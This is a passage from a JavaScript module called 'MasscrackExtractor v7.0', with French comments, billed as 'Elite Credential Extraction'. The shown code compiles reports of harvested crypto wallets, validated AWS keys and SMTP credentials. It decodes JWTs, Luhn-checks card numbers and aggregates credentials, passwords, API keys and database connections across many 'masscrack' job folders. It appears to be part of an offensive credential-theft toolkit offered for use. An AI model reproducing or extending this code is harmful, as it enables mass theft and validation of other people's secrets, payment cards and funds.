      `| SOL | ${s.wallets.sol} |`,
      `| XRP | ${s.wallets.xrp} |`,
      `| LTC | ${s.wallets.ltc} |`,
      `| DOGE | ${s.wallets.doge} |`,
      `| **TOTAL** | **${s.wallets.total}** |`,
      '',
      '## Validation',
      '',
      `- AWS keys trouvées: ${s.validated.aws}`,
      `- SMTP creds trouvés: ${s.validated.smtp}`,
      '',
      '## Outils',
      '',
      `- TruffleHog: ${s.tool_results.trufflehog} findings`,
      `- Gitleaks: ${s.tool_results.gitleaks} findings`,
    ].join('\n');
  }

  /**
   * Décode un JWT (sans vérification signature)
   */
  _decodeJWT(token) {
    try {
      const parts = token.split('.');
      if (parts.length !== 3) return null;
      const header = JSON.parse(Buffer.from(parts[0], 'base64').toString());
      const payload = JSON.parse(Buffer.from(parts[1], 'base64').toString());
      return {
        algorithm: header.alg || 'unknown',
        type: header.typ || 'JWT',
        issuer: payload.iss || null,
        subject: payload.sub || null,
        audience: payload.aud || null,
        expiration: payload.exp ? new Date(payload.exp * 1000).toISOString() : null,
        issuedAt: payload.iat ? new Date(payload.iat * 1000).toISOString() : null,
        claims: Object.keys(payload).filter(k => !['iss', 'sub', 'aud', 'exp', 'iat', 'nbf', 'jti'].includes(k)),
      };
    } catch {
      return { error: 'decode_failed' };
    }
  }

  _isInJsContext(content, index) {
    // Detect if match is inside minified JS code rather than config/clean text
    const surrounding = content.slice(Math.max(0, index - 50), Math.min(content.length, index + 50));
    // High density of special JS chars indicates minified JS
    const jsChars = (surrounding.match(/[{}().,;:[\]=>&|!]/g) || []).length;
    return jsChars > 15 || surrounding.includes('function') || surrounding.includes('return');
  }

  /**
   * Luhn check pour cartes bancaires
   */
  _luhnCheck(cardNumber) {
    const digits = cardNumber.replace(/\D/g, '');
    if (digits.length < 13 || digits.length > 19) return false;
    let sum = 0;
    let alt = false;
    for (let i = digits.length - 1; i >= 0; i--) {
      let num = parseInt(digits[i], 10);
      if (alt) { num *= 2; if (num > 9) num -= 9; }
      sum += num;
      alt = !alt;
    }
    return sum % 10 === 0;
  }

  _chunk(arr, size) {
    const chunks = [];
    for (let i = 0; i < arr.length; i += size) {
      chunks.push(arr.slice(i, i + size));
    }
    return chunks;
  }

  /**
   * Run extraction on ALL existing masscrack jobs
   */
  async extractAll() {
    const jobs = fs.readdirSync(this.outputBase)
      .filter(f => f.startsWith('mc_') && fs.statSync(path.join(this.outputBase, f)).isDirectory())
      .sort();

    console.log(`🎯 MASSCRACK EXTRACTOR v7.0 — ${jobs.length} jobs à traiter\n`);

    const allResults = [];
    for (const job of jobs) {
      const workDir = path.join(this.outputBase, job);
      console.log(`\n${'='.repeat(60)}`);
      console.log(`📦 Traitement: ${job}`);
      console.log('='.repeat(60));
      try {
        const res = await this.extract(workDir);
        allResults.push({ job, summary: res.summary, dir: workDir });
      } catch (err) {
        console.error(`❌ ${job}: ${err.message}`);
      }
    }

    // Rapport global
    const globalSummary = {
      timestamp: new Date().toISOString(),
      jobs_processed: jobs.length,
      total_credentials: allResults.reduce((sum, r) => sum + r.summary.grand_total_creds, 0),
      total_wallets: allResults.reduce((sum, r) => sum + r.summary.wallets.total, 0),
      per_job: allResults.map(r => ({
        job: r.job,
        creds: r.summary.grand_total_creds,
        smtp: r.summary.smtp_creds,
        aws: r.summary.aws_keys,
        db: r.summary.db_connections,
        api_keys: r.summary.api_keys,
        passwords: r.summary.passwords,
        wallets_total: r.summary.wallets.total,
      })),
    };

    const globalFile = path.join(this.outputBase, 'EXTRACTION_GLOBAL_v7.json');
    fs.writeFileSync(globalFile, JSON.stringify(globalSummary, null, 2));
    console.log(`\n\n🏆 RAPPORT GLOBAL: ${globalFile}`);
    console.log(`   ${globalSummary.total_credentials} credentials extraits au total`);
    console.log(`   ${globalSummary.total_wallets} wallets trouvés`);

    return globalSummary;
  }
}

module.exports = MasscrackExtractorV7;

// CLI standalone
if (require.main === module) {
  const args = process.argv.slice(2);
  const extractor = new MasscrackExtractorV7({
    deepFetch: !args.includes('--no-fetch'),
    concurrency: args.includes('--concurrency') ? parseInt(args[args.indexOf('--concurrency') + 1]) : 30,
  });

  if (args.includes('--all')) {
    extractor.extractAll().then(() => process.exit(0));
  } else if (args[0] && fs.existsSync(args[0])) {
    extractor.extract(args[0]).then(r => {
      console.log(JSON.stringify(r.summary, null, 2));
      process.exit(0);
    });
  } else {
    console.log('MasscrackExtractor v7.0 — Elite Credential Extraction');
    console.log('Usage: node masscrack-extractor-v7.js <workDir> [--no-fetch] [--concurrency N]');
    console.log('       node masscrack-extractor-v7.js --all');
  }
}